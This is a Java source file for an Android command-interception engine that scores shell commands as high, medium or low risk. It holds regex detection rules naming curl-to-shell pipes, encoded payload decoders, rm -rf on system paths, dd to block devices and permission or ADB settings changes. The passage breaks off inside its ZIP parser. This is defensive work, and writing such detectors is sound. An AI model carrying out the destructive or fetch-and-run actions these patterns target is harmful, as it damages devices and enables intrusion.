package com.claire.guard;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.DataFormatException;
import java.util.zip.GZIPInputStream;
import java.util.zip.Inflater;

/**
 * 高危命令识别与拦截引擎（纯 JVM 实现，零 android.* 依赖，桌面 JVM 可自测）。
 *
 * 管线（判定语义与主流程固定）：
 *   1. 静态特征粗筛：O(n) 扫描，放行绝大多数正常命令（P99 ≤1ms；输入超 64KB 先截断再扫）
 *   2. 解码还原：仅编码命中项执行；≤3 层嵌套、≤8MB 解码上限、100ms 解码预算（防解码炸弹/卡死）
 *   3. 风险分级：高危加密命令 / 高危未加密命令 / 中（可疑编码，默认阻止+页面二次确认可配置）/ 低放行
 *   4. 输出结构化事件（CommandShieldEvent）；JSON 日志与通知发布在 CommandShieldBus（Android 侧）
 *
 * 负载红线：纯函数式调用——零线程、零常驻缓存、零轮询。
 */
public final class CommandShieldEngine {

    /** 解码后字节上限 8MB。 */
    static final int MAX_DECODE_BYTES = 8 * 1024 * 1024;
    /** 单条命令解码预算 100ms。 */
    static final int MAX_DECODE_MS = 100;
    /** 嵌套解码最多 3 层。 */
    static final int MAX_DECODE_LAYERS = 3;
    /** 粗筛输入上限 64KB。 */
    static final int MAX_SCAN_LEN = 64 * 1024;
    /** 事件保留的原始命令长度。 */
    static final int MAX_CMD_STORE = 4096;

    // =====================================================================
    // 第 1 步：静态特征粗筛（Pattern 一次编译静态复用）
    // =====================================================================

    /** 解释器包装：sh -c / bash -c / su -c（仅上下文标记，单独出现不定级）。 */
    private static final Pattern P_WRAPPER = Pattern.compile(
            "(?:^|[;&|(]\\s*)(?:[a-zA-Z0-9./_-]*/)?(?:sh|bash|ksh|zsh|ash|su)\\s+-c(?:\\s|[\"'])");

    /** 不落地管道直执行 → 极高。 */
    private static final Pattern P_PIPE_EXEC = Pattern.compile(
            "(?:curl|wget)\\b[^\\n|;]*\\|\\s*(?:sudo\\s+)?(?:[a-zA-Z0-9./_-]*/)?(?:ba|k|z|da)?sh\\b"
          + "|\\|\\s*base64\\s+-[dD]\\s*\\|\\s*(?:[a-zA-Z0-9./_-]*/)?(?:ba)?sh\\b"
          + "|printf\\b[^\\n|;]*\\|\\s*(?:[a-zA-Z0-9./_-]*/)?(?:python[0-9.]*|perl|ruby|php|node|deno|(?:ba)?sh)\\b"
          + "|echo\\b[^\\n|;]*\\|\\s*(?:[a-zA-Z0-9./_-]*/)?(?:python[0-9.]*|perl|ruby|php|node|deno)\\b"
          + "|(?:openssl|xxd|base64|certutil|busybox\\s+base64)\\b[^\\n|;]*\\|\\s*(?:[a-zA-Z0-9./_-]*/)?(?:ba)?sh\\b");

    /** Base64 长串：连续 ≥40 字符 [A-Za-z0-9+/=]。 */
    private static final Pattern P_B64 = Pattern.compile("[A-Za-z0-9+/]{40,}={0,2}");
    /** 短 base64（仅当命令命中解码器组合时启用，如 atob('...') 短载荷）。 */
    private static final Pattern P_B64_SHORT = Pattern.compile("[A-Za-z0-9+/]{12,}={0,2}");

    /** Hex 长串：连续 ≥64 位 hex。提取时优先于 b64（纯 hex 串也是 b64 合法字符集，先取 hex 防误解）。 */
    private static final Pattern P_HEX = Pattern.compile("[0-9a-fA-F]{64,}");

    /** 连续 \xNN 转义序列。 */
    private static final Pattern P_HEX_ESC = Pattern.compile("(?:\\\\x[0-9a-fA-F]{2}){4,}");

    /** 连续 %NN URL 编码。 */
    private static final Pattern P_URL = Pattern.compile("(?:%[0-9a-fA-F]{2}){4,}");

    /** 连续 \NNN 八进制转义。 */
    private static final Pattern P_OCT = Pattern.compile("(?:\\\\[0-7]{3}){3,}");

    /** 连续 uXXXX 形式 unicode 转义。 */
    private static final Pattern P_UNI = Pattern.compile("(?:[\\\\]u[0-9a-fA-F]{4}){2,}");

    /** 解码器组合：显式解码工具/API（含 AES 加密形态 openssl enc -d）。 */
    private static final Pattern P_DECODER = Pattern.compile(
            "base64\\s+-[dD](?![a-zA-Z])|base64\\s+--decode|xxd\\s+-r|xxd\\s+-p\\s+-r"
          + "|openssl\\s+enc\\s+-d\\b|openssl\\s+(?:enc\\s+)?-aes-(?:128|192|256)-(?:cbc|ecb|ctr|gcm)\\b"
          + "|openssl\\s+base64\\s+-d|certutil\\s+-decode\\b|b64decode|fromCharCode\\s*\\(|atob\\s*\\("
          + "|python[23]?\\s+-c\\b[^\\n;]*b64decode|perl\\s+-MMIME::Base64|echo\\b[^\\n|;]*\\|\\s*base64\\s+-d");

    /** rot13：tr 字母表旋转解码器，或已 rot13 化的高危词密文（rm -rf→ez -es 等）。 */
    private static final Pattern P_ROT = Pattern.compile(
            "tr\\s+(?:-d\\s+)?[^\\n;]{0,40}?(?:N-ZA-Mn-za-m|n-za-mN-Z)"
          + "|\\b(?:ez\\s+-es\\b|zxsf\\b|zbhag\\s+-b|puzbq\\s+777|frgcebc\\b|frggvatf\\s+chg\\s+frpher"
          + "|cz\\s+tenag\\b|sbezng\\b|renfr\\b|fu\\s+-p\\b)");

    // ---- 明文高危规则（未编码直接命中）----

    /** rm -rf 关键路径 / 删根。 */
    private static final Pattern P_PLAIN_RM = Pattern.compile(
            "\\brm\\s+(?:-[a-zA-Z]*[rf][a-zA-Z]*\\s+|--no-preserve-root\\s+)*(?:/\\*|/~|/|/system\\b|/data\\b"
          + "|/vendor\\b|/product\\b|/boot\\b|/storage\\b|/sdcard\\b|/mnt\\b|\\$HOME\\b|\\$PREFIX\\b)");

    /** 格式化/擦写类：mkfs、flash_image、format、fdisk、erase、wipe。 */
    private static final Pattern P_PLAIN_ERASE = Pattern.compile(
            "\\bmkfs(?:\\.[a-z0-9.]+)?\\b|\\bnewfs_msdos\\b|\\bmke2fs\\b|\\bflash_image\\b|\\berase_image\\b"
          + "|fastboot\\s+erase\\b|\\bformat\\b[^\\n;]{0,24}?(?:/data|/system|/cache|ext[234]|/dev/)"
          + "|\\bfdisk\\s+/dev/|\\bwipe\\s+/data");

    /** dd 写块设备。 */
    private static final Pattern P_PLAIN_DD = Pattern.compile(
            "\\bdd\\b[^\\n;]{0,200}?of=(?:/dev/block|/dev/sd|/dev/mmcblk|/dev/nvme|/dev/dm-)");

    /** mount 重挂载系统分区为可写。 */
    private static final Pattern P_PLAIN_MOUNT = Pattern.compile(
            "\\bmount\\b[^\\n;]{0,160}?(?:-o\\s+(?:remount|rw)|remount)[^\\n;]{0,80}"
          + "|\\bmount\\b[^\\n;]{0,120}?/dev/block[^\\n;]{0,80}?\\brw\\b");

    /** chmod/chown 系统目录（777/特殊位），不误伤普通开发场景 chmod 777 ./gradlew。 */
    private static final Pattern P_PLAIN_CHMOD = Pattern.compile(
            "\\bchmod\\s+(?:-R\\s+)?(?:777|4777|6777|7577)[^\\n;]{0,80}?/(?:system|vendor|data|dev|etc|proc|sys|sbin)\\b"
          + "|\\bchmod\\s+4777\\b|\\bchown\\b[^\\n;]{0,120}?root[^\\n;]{0,80}?/(?:system|vendor|data|etc)\\b");

    /** pm grant/revoke 关键权限（放权/夺权）。 */
    private static final Pattern P_PLAIN_GRANT = Pattern.compile(
            "\\bpm\\s+(?:grant|revoke)\\b[^\\n;]{0,160}?(?:WRITE_SECURE_SETTINGS|SYSTEM_ALERT_WINDOW"
          + "|BIND_ACCESSIBILITY_SERVICE|BIND_DEVICE_ADMIN|CHANGE_COMPONENT_ENABLED_STATE|MANAGE_EXTERNAL_STORAGE"
          + "|PACKAGE_USAGE_STATS|QUERY_ALL_PACKAGES|WRITE_SETTINGS|READ_SMS|SEND_SMS|RECORD_AUDIO|CAMERA"
          + "|ACCESS_FINE_LOCATION|READ_CONTACTS|READ_CALL_LOG|MANAGE_DEVICE_POLICY|REQUEST_INSTALL_PACKAGES)");

    /** settings put secure/global 关键项（开 ADB/允许未知来源/挂无障碍服务等）。 */
    private static final Pattern P_PLAIN_SETTINGS = Pattern.compile(
            "\\bsettings\\s+put\\s+secure\\b[^\\n;]{0,120}?(?:adb_enabled|install_non_market_apps"
          + "|accessibility_enabled|enabled_accessibility_services|device_provisioned|mock_location"
          + "|development_settings_enabled)"
          + "|\\bsettings\\s+put\\s+global\\b[^\\n;]{0,120}?(?:adb_enabled|http_proxy|airplane_mode_on|package_verifier_enable)");

    /** setprop 系统关键属性。 */
    private static final Pattern P_PLAIN_SETPROP = Pattern.compile(
            "\\bsetprop\\s+(?:ro\\.|persist\\.|sys\\.|ctl\\.|service\\.|debug\\.)[a-z0-9_.]+\\b");

    /** 脚本执行器组合：node/deno/qjs/rhino/python -c/perl -e/powershell 等。 */
    private static final Pattern P_SCRIPT_EXEC = Pattern.compile(
            "(?:\\bnode(?:js)?\\b|\\bdeno\\b|\\bqjs\\b|\\brhino\\b)[^\\n;]{0,200}?(?:base64|b64decode|curl\\b|wget\\b"
          + "|eval\\s*\\(|child_process|atob\\s*\\(|fromCharCode)"
          + "|\\bnode(?:js)?\\s+-e\\b|\\bdeno\\s+eval\\b|\\bpython[0-9.]*\\s+-c\\b|\\bperl\\s+-[eE]\\b"
          + "|\\bruby\\s+-[eE]\\b|\\bphp\\s+-r\\b|\\bpowershell(?:\\.exe)?\\s+-(?:enc|e|ep|ExecutionPolicy|NoP|noni)[^\\n;]{0,40}"
          + "|\\bcscript\\b|\\bwscript\\b");

    /** 常规命令首词：任何情况下定级不得高于「低」。 */
    private static final String COMMON_CMDS =
            " ls cat cd echo pwd date ps top df du mv cp mkdir rmdir touch chmod chown ln find grep egrep "
          + "sed awk head tail less more wc sort uniq cut tr id whoami uname uptime dumpsys getprop logcat "
          + "am pm settings cmd service content input wm ime screencap screenrecord monkey ping netstat "
          + "ifconfig ip route clear exit history export unset source read sleep true false test which whereis ";

    // ---- 脚本内容定性（解码后为文本时）----

    private static final Pattern P_JS_EVAL = Pattern.compile("eval\\s*\\(");
    private static final Pattern P_JS_PACKER = Pattern.compile("eval\\s*\\(\\s*function\\s*\\(\\s*p\\s*,\\s*a\\s*,");
    private static final Pattern P_JS_EXTRA = Pattern.compile(
            "Function\\s*\\(|atob\\s*\\(|fromCharCode|require\\s*\\(\\s*['\"]child_process|document\\.write"
          + "|WScript\\.Shell|btoa\\s*\\(");
    private static final Pattern P_PS = Pattern.compile(
            "powershell\\s+-(?:enc|e\\b|ep\\s+bypass|nop|w\\s+hidden)|-EncodedCommand\\b|FromBase64String"
          + "|Invoke-Expression|\\bIEX\\s*\\(|System\\.Net\\.WebClient|DownloadString");
    private static final Pattern P_VBS = Pattern.compile(
            "CreateObject\\s*\\(\\s*[\"']WScript\\.Shell|\\bcscript\\b|\\bwscript\\b");
    private static final Pattern P_PY = Pattern.compile(
            "subprocess|os\\.system|urllib\\.request|socket\\.|__import__\\s*\\(\\s*['\"]os");
    private static final Pattern P_ESC_RUN = Pattern.compile(
            "(?:\\\\x[0-9a-fA-F]{2}){6,}|(?:[\\\\]u[0-9a-fA-F]{4}){4,}");
    private static final Pattern P_SHEBANG_DL = Pattern.compile(
            "#![^\\n]*\\n[\\s\\S]{0,400}?(?:curl\\b|wget\\b)");

    private static final Pattern P_DANGER_API = Pattern.compile(
            "eval\\s*\\(|atob\\s*\\(|child_process|fromCharCode|os\\.system|subprocess|urllib\\.request"
          + "|Invoke-Expression|\\bIEX\\s*\\(|WScript\\.Shell|FromBase64String|DownloadString|CreateObject");

    // =====================================================================

    private CommandShieldEngine() {
    }

    /**
     * 对一条命令做完整判定。线程安全、无状态、同步返回（受解码预算约束）。
     *
     * @param cmd     原始命令文本
     * @param pkg     来源包名（可为空）
     * @param uid     来源 UID（未知给 -1）
     * @param channel 来源通道：hook / proc / accessibility / inline
     */
    public static CommandShieldEvent evaluate(String cmd, String pkg, int uid, String channel) {
        CommandShieldEvent ev = new CommandShieldEvent();
        ev.timeMillis = System.currentTimeMillis();
        ev.timeText = new SimpleDateFormat("MM-dd HH:mm:ss", Locale.getDefault()).format(new Date(ev.timeMillis));
        ev.pkg = pkg == null ? "" : pkg;
        ev.uid = uid;
        ev.channel = channel == null ? "" : channel;

        if (cmd == null || cmd.trim().isEmpty()) {
            return low(ev);
        }
        ev.cmdRaw = cmd.length() > MAX_CMD_STORE ? cmd.substring(0, MAX_CMD_STORE) : cmd;
        ev.fingerprint = fingerprint(cmd);

        // ---- 第 1 步：静态特征粗筛（O(n)）----
        String src = cmd.length() > MAX_SCAN_LEN ? cmd.substring(0, MAX_SCAN_LEN) : cmd;
        scan(src, ev);

        // ---- 常规命令直通：任何情况下不得高于「低」 ----
        if (isCommonCommand(cmd, ev)) {
            return low(ev);
        }

        // ---- 第 3 步：明文高危特征（未编码也直接命中）→ 高危未加密命令 ----
        if (!ev.hitPlainRules.isEmpty()) {
            ev.level = CommandShieldEvent.LEVEL_HIGH;
            ev.action = CommandShieldEvent.ACTION_BLOCK;
            // rot13 伪装的高危破坏操作经编码掩盖真实操作 → 归加密类
            ev.threatCategory = ev.hitEncTypes.contains("rot") ? CommandShieldEvent.CAT_ENC : CommandShieldEvent.CAT_PLAIN;
            return ev;
        }

        // ---- 不落地管道直执行 → 极高 ----
        if (ev.pipeExec) {
            ev.level = CommandShieldEvent.LEVEL_HIGH;
            ev.action = CommandShieldEvent.ACTION_BLOCK;
            ev.threatCategory = ev.hitEncTypes.isEmpty() ? CommandShieldEvent.CAT_PLAIN : CommandShieldEvent.CAT_ENC;
            return ev;
        }

        // ---- 第 2 步：解码还原（仅编码命中项执行）----
        if (!ev.hitEncTypes.isEmpty()) {
            decodeCascade(src, ev);
            if (isDynLoad(ev) || !ev.decScripts.isEmpty()) {
                // 解码后为可执行/可加载代码，或脚本内容恶意定性 → 高危加密命令
                ev.level = CommandShieldEvent.LEVEL_HIGH;
                ev.action = CommandShieldEvent.ACTION_BLOCK;
                ev.threatCategory = CommandShieldEvent.CAT_ENC;
                return ev;
            }
            if (isUnknownStrong(ev)) {
                // 解码为未知二进制 / 强痕迹解码失败 → 中：默认阻止 + 页面二次确认（可配置）
                ev.level = CommandShieldEvent.LEVEL_MED;
                ev.action = CommandShieldEvent.ACTION_BLOCK;
                ev.threatCategory = CommandShieldEvent.CAT_ENC;
                return ev;
            }
            // 解码后为无害文本 / 痕弱 → 放行
            return low(ev);
        }

        // ---- 明文脚本引擎执行危险代码（无编码痕迹）→ 高危未加密命令 ----
        if (ev.scriptExecCombo && P_DANGER_API.matcher(src).find()) {
            ev.level = CommandShieldEvent.LEVEL_HIGH;
            ev.action = CommandShieldEvent.ACTION_BLOCK;
            ev.threatCategory = CommandShieldEvent.CAT_PLAIN;
            return ev;
        }

        return low(ev);
    }

    private static CommandShieldEvent low(CommandShieldEvent ev) {
        ev.level = CommandShieldEvent.LEVEL_LOW;
        ev.action = CommandShieldEvent.ACTION_ALLOW;
        return ev;
    }

    // =====================================================================
    // 第 1 步实现：粗筛
    // =====================================================================

    private static void scan(String src, CommandShieldEvent ev) {
        if (P_WRAPPER.matcher(src).find()) ev.wrapperHit = true;
        if (P_PIPE_EXEC.matcher(src).find()) ev.pipeExec = true;
        if (P_SCRIPT_EXEC.matcher(src).find()) ev.scriptExecCombo = true;
        if (P_B64.matcher(src).find()) ev.hitEncTypes.add("b64");
        if (P_HEX.matcher(src).find()) ev.hitEncTypes.add("hex");
        if (P_HEX_ESC.matcher(src).find()) ev.hitEncTypes.add("hexesc");
        if (P_URL.matcher(src).find()) ev.hitEncTypes.add("url");
        if (P_OCT.matcher(src).find()) ev.hitEncTypes.add("oct");
        if (P_UNI.matcher(src).find()) ev.hitEncTypes.add("unicode");
        if (P_DECODER.matcher(src).find()) ev.hitEncTypes.add("decoder");
        if (P_ROT.matcher(src).find()) ev.hitEncTypes.add("rot");

        if (P_PLAIN_RM.matcher(src).find()) ev.hitPlainRules.add("rm-rf-root");
        if (P_PLAIN_ERASE.matcher(src).find()) ev.hitPlainRules.add("erase-format");
        if (P_PLAIN_DD.matcher(src).find()) ev.hitPlainRules.add("dd-block-dev");
        if (P_PLAIN_MOUNT.matcher(src).find()) ev.hitPlainRules.add("remount-rw");
        if (P_PLAIN_CHMOD.matcher(src).find()) ev.hitPlainRules.add("chmod-sys-dir");
        if (P_PLAIN_GRANT.matcher(src).find()) ev.hitPlainRules.add("pm-grant-priv");
        if (P_PLAIN_SETTINGS.matcher(src).find()) ev.hitPlainRules.add("settings-put-secure");
        if (P_PLAIN_SETPROP.matcher(src).find()) ev.hitPlainRules.add("setprop-sys");
    }

    /**
     * 常规命令直通：首词是常规工具，且未命中明文高危/管道直执行/脚本执行器组合。
     * 带普通编码数据（如 cat 长 base64 密钥文件）也保持 ≤ 低，守住误报底线。
     * 首词本身是解码工具（base64/xxd/openssl/certutil）视为"显式解码"而非常规查看，不享受直通。
     */
    private static boolean isCommonCommand(String cmd, CommandShieldEvent ev) {
        if (ev.pipeExec || !ev.hitPlainRules.isEmpty() || ev.scriptExecCombo) return false;
        String c = cmd.trim();
        int i = c.indexOf(' ');
        String first = (i < 0 ? c : c.substring(0, i)).toLowerCase(Locale.ROOT);
        if (first.isEmpty() || first.length() > 16) return false;
        if (!COMMON_CMDS.contains(" " + first + " ")) return false;
        if (ev.hitEncTypes.contains("decoder") || ev.hitEncTypes.contains("rot")) return false;
        return true;
    }

    // =====================================================================
    // 第 2 步实现：解码还原
    // =====================================================================

    private enum K { B64, HEX, HEXESC, URL, OCT, UNI, ROT }

    private static final class Decoded {
        K kind;
        byte[] data;
        /** 载荷源串长度（解码失败时用于痕迹强弱判定）。 */
        int srcLen;
    }

    /**
     * 解码级联：就地解码 + 魔数/归档/脚本定性，≤3 层嵌套、8MB 上限、100ms 预算。
     * 结果写回 ev.decMagic/decEntries/decScripts/decLayers/decSize/decNote。
     */
    private static void decodeCascade(String cmd, CommandShieldEvent ev) {
        long t0 = System.currentTimeMillis();
        String cur = cmd;
        for (int depth = 1; depth <= MAX_DECODE_LAYERS; depth++) {
            if (System.currentTimeMillis() - t0 > MAX_DECODE_MS) {
                ev.decNote = "timeout";
                return;
            }
            Decoded d = extractPayload(cur, ev.hitEncTypes.contains("decoder"));
            if (d == null) {
                if (ev.decLayers == 0) ev.decNote = "no-payload";
                return;
            }
            if (d.data == null || d.data.length == 0) {
                if (ev.decLayers == 0) {
                    ev.decNote = "decode-fail";
                    ev.decSize = d.srcLen; // 载荷长度作为痕迹强度
                }
                return;
            }
            if (d.data.length > MAX_DECODE_BYTES) {
                ev.decSize = d.data.length;
                ev.decLayers = depth - 1;
                ev.decNote = "oversize";
                return;
            }
            ev.decLayers = depth;
            ev.decSize = d.data.length;

            MagicResult mr = sniff(d.data);
            if (mr != null) {
                ev.decMagic = mr.magic;
                ev.decEntries = mr.entries;
                if (!mr.scripts.isEmpty()) ev.decScripts = CommandShieldEvent.join(mr.scripts);
                ev.decNote = mr.note;
                return;
            }
            if (looksText(d.data)) {
                String txt = textOf(d.data);
                List<String> feats = scriptAnalyze(txt);
                if (!feats.isEmpty()) {
                    ev.decScripts = CommandShieldEvent.join(feats);
                    ev.decNote = "malicious-script";
                    return;
                }
                // 无害文本：检查是否还有下一层编码（嵌套解码）
                if (hasEncTrace(txt)) {
                    cur = txt;
                    continue;
                }
                ev.decNote = "benign-text";
                return;
            }
            ev.decNote = "unknown-binary";
            return;
        }
    }

    /**
     * 提取并解码下一层载荷。优先级：转义序列 → hex（先于 b64，纯 hex 串同属 b64 字符集，
     * 先取 hex 避免把 hex 串当 b64 解出垃圾）→ base64 →（decoder 组合命中时）短 base64 → rot13 整串还原。
     */
    private static Decoded extractPayload(String s, boolean decoder) {
        Decoded d;
        d = decodeEscSeq(s); if (d != null) return d;
        d = decodeHex(s);    if (d != null) return d;
        d = decodeB64(s);    if (d != null) return d;
        if (decoder) {
            d = decodeB64Short(s);
            if (d != null) return d;
        }
        d = decodeRot(s);    if (d != null) return d;
        return null;
    }

    /** 转义序列载荷：xNN、NNN 八进制、uXXXX 形式 unicode、%NN URL 编码（按出现量选主形态）。 */
    private static Decoded decodeEscSeq(String s) {
        Matcher mx = Pattern.compile("\\\\x([0-9a-fA-F]{2})").matcher(s);
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        int n = 0;
        while (mx.find()) {
            out.write(Integer.parseInt(mx.group(1), 16));
            n++;
        }
        if (n >= 4) return filled(K.HEXESC, out);
        out.reset();
        n = 0;
        Matcher mo = Pattern.compile("\\\\([0-7]{3})").matcher(s);
        while (mo.find()) {
            out.write(Integer.parseInt(mo.group(1), 8));
            n++;
        }
        if (n >= 3) return filled(K.OCT, out);
        out.reset();
        n = 0;
        Matcher mu = Pattern.compile("[\\\\]u([0-9a-fA-F]{4})").matcher(s);
        while (mu.find()) {
            char c = (char) Integer.parseInt(mu.group(1), 16);
            if (c != 0) {
                for (byte b : String.valueOf(c).getBytes(StandardCharsets.UTF_8)) out.write(b);
                n++;
            }
        }
        if (n >= 2) return filled(K.UNI, out);
        out.reset();
        n = 0;
        Matcher mp = Pattern.compile("%([0-9a-fA-F]{2})").matcher(s);
        while (mp.find()) {
            out.write(Integer.parseInt(mp.group(1), 16));
            n++;
        }
        if (n >= 4) return filled(K.URL, out);
        return null;
    }

    private static Decoded filled(K k, ByteArrayOutputStream out) {
        if (out.size() > MAX_DECODE_BYTES) {
            Decoded d = new Decoded();
            d.kind = k;
            d.data = null;
            d.srcLen = out.size();
            return d;
        }
        Decoded d = new Decoded();
        d.kind = k;
        d.data = out.toByteArray();
        d.srcLen = out.size();
        return d;
    }

    /** hex 长串载荷。 */
    private static Decoded decodeHex(String s) {
        Matcher m = P_HEX.matcher(s);
        if (!m.find()) return null;
        String h = m.group();
        if ((h.length() & 1) != 0) h = h.substring(0, h.length() - 1);
        if (h.length() < 64 || h.length() / 2 > MAX_DECODE_BYTES) return null;
        byte[] out = new byte[h.length() / 2];
        for (int i = 0; i < out.length; i++) {
            out[i] = (byte) Integer.parseInt(h.substring(i * 2, i * 2 + 2), 16);
        }
        Decoded d = new Decoded();
        d.kind = K.HEX;
        d.data = out;
        d.srcLen = h.length();
        return d;
    }

    /** base64 长串载荷：取最长候选、尾部 = 合法（长度 mod 4 != 1）；解码异常时 data=null 留上层定弱痕迹。 */
    private static Decoded decodeB64(String s) {
        Matcher m = P_B64.matcher(s);
        String best = null;
        while (m.find()) {
            String cand = m.group();
            int len = cand.length();
            while (len > 0 && cand.charAt(len - 1) == '=') len--;
            if (len % 4 == 1) {
                while (len % 4 != 0) len--;
                if (len < 40) continue;
                cand = cand.substring(0, len);
            }
            if (best == null || cand.length() > best.length()) best = cand;
        }
        if (best == null) return null;
        Decoded d = new Decoded();
        d.kind = K.B64;
        d.srcLen = best.length();
        if (best.length() / 4 * 3 > MAX_DECODE_BYTES) {
            d.data = null;
            return d;
        }
        try {
            d.data = java.util.Base64.getDecoder().decode(best);
            return d;
        } catch (IllegalArgumentException e) {
            d.data = null; // 解码失败：强痕迹时上层降为「中」
            return d;
        }
    }

    /** 短 base64 载荷（解码器组合命中时启用）：要求含数字且 padding 合法，降低把普通单词当 base64 的概率。 */
    private static Decoded decodeB64Short(String s) {
        Matcher m = P_B64_SHORT.matcher(s);
        String best = null;
        while (m.find()) {
            String cand = m.group();
            int len = cand.length();
            while (len > 0 && cand.charAt(len - 1) == '=') len--;
            if (len % 4 == 1 || len < 12) continue;
            if (!cand.matches(".*[0-9].*")) continue;
            cand = cand.substring(0, len);
            if (best == null || cand.length() > best.length()) best = cand;
        }
        if (best == null) return null;
        Decoded d = new Decoded();
        d.kind = K.B64;
        d.srcLen = best.length();
        try {
            d.data = java.util.Base64.getDecoder().decode(best);
            return d;
        } catch (IllegalArgumentException e) {
            d.data = null;
            return d;
        }
    }

    /** rot13 载荷：对整个候选文本做 rot13 还原（整串加密的常见形态）。 */
    private static Decoded decodeRot(String s) {
        if (s.length() > 128 * 1024) return null;
        byte[] data = rot13(s).getBytes(StandardCharsets.UTF_8);
        Decoded d = new Decoded();
        d.kind = K.ROT;
        d.data = data;
        d.srcLen = data.length;
        return d;
    }

    private static boolean hasEncTrace(String txt) {
        return P_B64.matcher(txt).find() || P_HEX.matcher(txt).find()
                || P_HEX_ESC.matcher(txt).find() || P_URL.matcher(txt).find()
                || P_UNI.matcher(txt).find() || P_OCT.matcher(txt).find();
    }

    // =====================================================================
    // 魔术字节 / ZIP 归档解析 / 脚本定性
    // =====================================================================

    private static final class MagicResult {
        String magic;
        String entries = "";
        final List<String> scripts = new ArrayList<>();
        String note = "";
    }

    /** 魔术字节校验：ZIP(解析目录) / ELF / dex / MZ / CAFEBABE / gzip(解一层再嗅) / #!。 */
    private static MagicResult sniff(byte[] raw) {
        if (raw.length < 4) return null;
        if (raw[0] == 'P' && raw[1] == 'K' && raw[2] == 3 && raw[3] == 4) {
            MagicResult r = new MagicResult();
            r.magic = "ZIP";
            parseZip(raw, r);
            return r;
        }
        if ((raw[0] & 0xFF) == 0x7F && raw[1] == 'E' && raw[2] == 'L' && raw[3] == 'F') {
            MagicResult r = new MagicResult();
            r.magic = "ELF";
            return r;
        }
        if (raw[0] == 'd' && raw[1] == 'e' && raw[2] == 'x' && raw[3] == '\n') {
            MagicResult r = new MagicResult();
            r.magic = "DEX";
            return r;
        }
        if (raw[0] == 'M' && raw[1] == 'Z') {
            MagicResult r = new MagicResult();
            r.magic = "MZ";
            return r;
        }
        if ((raw[0] & 0xFF) == 0xCA && (raw[1] & 0xFF) == 0xFE
                && (raw[2] & 0xFF) == 0xBA && (raw[3] & 0xFF) == 0xBE) {
            MagicResult r = new MagicResult();
            r.magic = "CLASS";
            return r;
        }
        if (raw[0] == '#' && raw[1] == '!') {
            MagicResult r = new MagicResult();
            r.magic = "SHEBANG";
            r.scripts.addAll(scriptAnalyze(textOf(raw)));
            r.note = "shebang";
            return r;
        }
        // 良性内容嗅探：图片 / PDF / DER 证书 → 放行（编码无害文件不误报）
        if (raw[0] == (byte) 0x89 && raw[1] == 'P' && raw[2] == 'N' && raw[3] == 'G') {
            MagicResult r = new MagicResult();
            r.magic = "PNG";
            r.note = "benign-file";
            return r;
        }
        if (raw[0] == (byte) 0xFF && raw[1] == (byte) 0xD8) {
            MagicResult r = new MagicResult();
            r.magic = "JPG";
            r.note = "benign-file";
            return r;
        }
        if (raw[0] == 'G' && raw[1] == 'I' && raw[2] == 'F' && raw[3] == '8') {
            MagicResult r = new MagicResult();
            r.magic = "GIF";
            r.note = "benign-file";
            return r;
        }
        if (raw[0] == 'B' && raw[1] == 'M') {
            MagicResult r = new MagicResult();
            r.magic = "BMP";
            r.note = "benign-file";
            return r;
        }
        if (raw[0] == '%' && raw[1] == 'P' && raw[2] == 'D' && raw[3] == 'F') {
            MagicResult r = new MagicResult();
            r.magic = "PDF";
            r.note = "benign-file";
            return r;
        }
        if ((raw[0] & 0xFF) == 0x30 && (raw[1] & 0xFF) == 0x82) {
            MagicResult r = new MagicResult();
            r.magic = "DER";
            r.note = "benign-file";
            return r;
        }
        if (raw[0] == (byte) 0x1F && raw[1] == (byte) 0x8B) {
            // gzip：解一层再嗅探（常见压缩后编码形态）
            try {
                byte[] inner = gunzip(raw);
                if (inner != null) {
                    MagicResult r = sniff(inner);
                    if (r != null) {
                        if ("ZIP".equals(r.magic)) return r; // note 已按 ZIP 语义
                        r.note = "gzip+" + r.magic;
                        return r;
                    }
                }
            } catch (IOException ignored) {
            }
        }
        return null;
    }

    private static byte[] gunzip(byte[] raw) throws IOException {
        GZIPInputStream gz = new GZIPInputStream(new ByteArrayInputStream(raw));
        ByteArrayOutputStream out = new ByteArrayOutputStream(Math.min(raw.length * 4, 1024 * 1024));
        byte[] buf = new byte[8192];
        int n;
        int total = 0;
        while ((n = gz.read(buf)) > 0) {
            total += n;
            if (total > MAX_DECODE_BYTES) return null;
            out.write(buf, 0, n);
        }
        return out.toByteArray();
    }

    // ---- ZIP central directory ----

    private static final int ZIP_EOCD_SIG = 0x06054b50;
    private static final int ZIP_CENTRAL_SIG = 0x02014b50;
    private static final int ZIP_LOCAL_SIG = 0x04034b50;

    /**
     * 手写 ZIP central directory 解析（不整包解压，省内存防炸弹）：
     *   - .dex/.so/.apk/.jar/.class 条目或 unix 可执行位 → 动态加载代码特征
     *   - .js/.sh/.ps1/.vbs/.bat/.py/.cmd 条目（≤1MB）→ 解出内容做脚本定性，而非仅认二进制格式
     */
    private static void parseZip(byte[] raw, MagicResult r) {
        int eocd = findEocd(raw);
        if (eocd < 0) {
            r.note = "zip-no-eocd";
            return;
        }
        int total = le16(raw, eocd + 10);
        int cdSize = le32(raw, eocd + 12);
        int cdOff = le32(raw, eocd + 16);
        if (total <= 0 || total > 4096 || cdOff < 0 || cdOff + cdSize > raw.length) {
            r.note = "zip-bad-cd";
            return;
        }
        boolean dyn = false;
        boolean execBit = false;
        List<String> names = new ArrayList<>();
        List<String> scriptFeats = new ArrayList<>();
        int pos = cdOff;
        int end = cdOff + cdSize;
        int scanned = 0;
        while (pos + 46 <= end && scanned < total) {
            if (le32(raw, pos) != ZIP_CENTRAL_SIG) break;
            int flags = le16(raw, pos + 8);
            int method = le16(raw, pos + 10);
            int uncomp = le32(raw, pos + 24);
            int nameLen = le16(raw, pos + 28);
            int extraLen = le16(raw, pos + 30);
            int commLen = le16(raw, pos + 32);
            int attrs = le32(raw, pos + 38);
            int lho = le32(raw, pos + 42);
            if (nameLen <= 0 || nameLen > 512 || pos + 46 + nameLen + extraLen + commLen > end) break;
            String name = new String(raw, pos + 46, nameLen, StandardCharsets.UTF_8);
            String low = name.toLowerCase(Locale.ROOT);
            if (low.endsWith(".dex") || low.endsWith(".so") || low.endsWith(".apk")
